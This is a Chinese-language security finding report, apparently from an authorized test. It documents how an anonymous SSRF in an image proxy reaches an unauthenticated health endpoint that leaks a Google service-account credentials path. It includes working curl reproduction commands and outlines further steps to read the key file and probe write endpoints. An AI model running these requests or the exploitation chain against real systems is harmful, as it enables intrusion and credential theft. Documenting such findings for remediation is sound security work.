# OTC Exposure Tool v1.0.0 —— 未授权 /api/health 泄露凭据文件路径

## 结论
K8s 集群内 `otc-exposure-backend`（mt-risk 命名空间，ClusterIP 10.3.74.22:8003）为 Flask 自研工具
「OTC Exposure Tool v1.0.0」，`GET /` 与 `GET /api/health` 均**无需任何认证**即可读取：

```json
GET /api/health   (200, application/json)
{
  "status": "healthy",
  "database": "connected",
  "sheets_configured": true,
  "sync_interval": 3600,
  "credentials_file": "/app/credentials/credentials.json"
}

GET /        (200, application/json)
{"app": "OTC Exposure Tool", "status": "healthy", "version": "1.0.0"}
```

泄露点：
- Google 服务账号凭据文件的**容器内绝对路径**（不是内容）→ 把"需要一个任意文件读原语"降级为"已知确切路径"。
- `database=connected` / `sheets_configured=true` / `sync_interval=3600` → 证明后端确实接上了库与 Sheets、
  每小时同步一次，可据此判断该 Pod 是不是活跃的业务链路（而非废弃副本）。

## 前置条件
1. 一个**回显上游响应体**的匿名 GET-SSRF。本例：站点自研 Django 图片代理
   `GET /cdn/images/<任意hash>/?url=<URL编码的内网URL>`，匿名可用；`<hash>` 只是缓存键
   （内部按 `md5(url)` 做 key，**每次换随机值**，否则命中旧缓存）。
2. SSRF 出口能路由到目标 ClusterIP:端口。Pod 会重调度 ⇒ 每次现查 Prometheus：
   `kube_endpoint_ports{namespace="mt-risk"}` / `kube_service_info`。
3. 本机若配了系统代理，必须 `--noproxy '*'`，否则状态码与体积判据全被污染。

## 复现请求
```bash
# ① 指纹：证明是自研 Flask 工具，不是通用中间件默认页
curl -sS --noproxy '*' -G 'https://<SITE>/cdn/images/<rand16hex>/' \
  --data-urlencode 'url=http://10.3.74.22:8003/'

# ② 主判据：health 详情
curl -sS --noproxy '*' -G 'https://<SITE>/cdn/images/<new-rand16hex>/' \
  --data-urlencode 'url=http://10.3.74.22:8003/api/health'
```

## 判据
- ① `200` + `{"app":"OTC Exposure Tool","version":"1.0.0"}` → 组件与版本指纹坐实。
- ② `200` + JSON 同时含 `credentials_file` 和 `database`/`status` → 成立。

## 负面对照（重要，避免误判）
经同一个图片代理请求下列路径，全部返回**固定 7194 字节的 404 页**：

```
/api/     /docs     /openapi.json     /console
```

说明该图片代理对非 2xx 上游响应有统一错误页，会把真实响应"掩掉"。
因此**看到 7194B 的 404 不能断言端点不存在**——要么换端口/换 Service 名再试，
要么确认该代理是否只透传 2xx。反过来，只要拿到 2xx 的 JSON 就必须以它为准。

## 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 404 / 空格 / 代理自身错误页 | `url` 未 URL 编码，`://` 与 `?` 被二次解析 | 用 `-G --data-urlencode` |
| 结果与上次完全相同 | 复用 hash 命中 `md5(url)` 缓存 | 每次换随机 hash |
| 连不上 | Pod 已重调度，IP 变了 | 从 Prometheus 现查 endpoint IP |
| 状态码/体积怪异 | 本机系统代理介入 | `curl --noproxy '*'` |

## 后续利用方向（本条未验证，不要写成已成功）
1. 拿到 `/app/credentials/credentials.json` 这个绝对路径后，去找**文件读原语**：
   同环境路径穿越、SSRF 的 `file://` 支持、或该 Flask 工具自身的下载/模板接口。
   读到 SA JSON 即等于拿到 Google 服务账号私钥 → 可操盘对应的 OTC exposure Sheets。
2. 按业务语义（每小时同步 Sheets）探测其写面（sync/refresh/upload 类 POST）。
   这是**写操作**，需在授权范围内且有回落手段再动。
3. 与同环境的 Prometheus / kube-state-metrics Secret 名称清单、Kafka Connect 配置串联，
   可把「读哪个文件」精确定位。
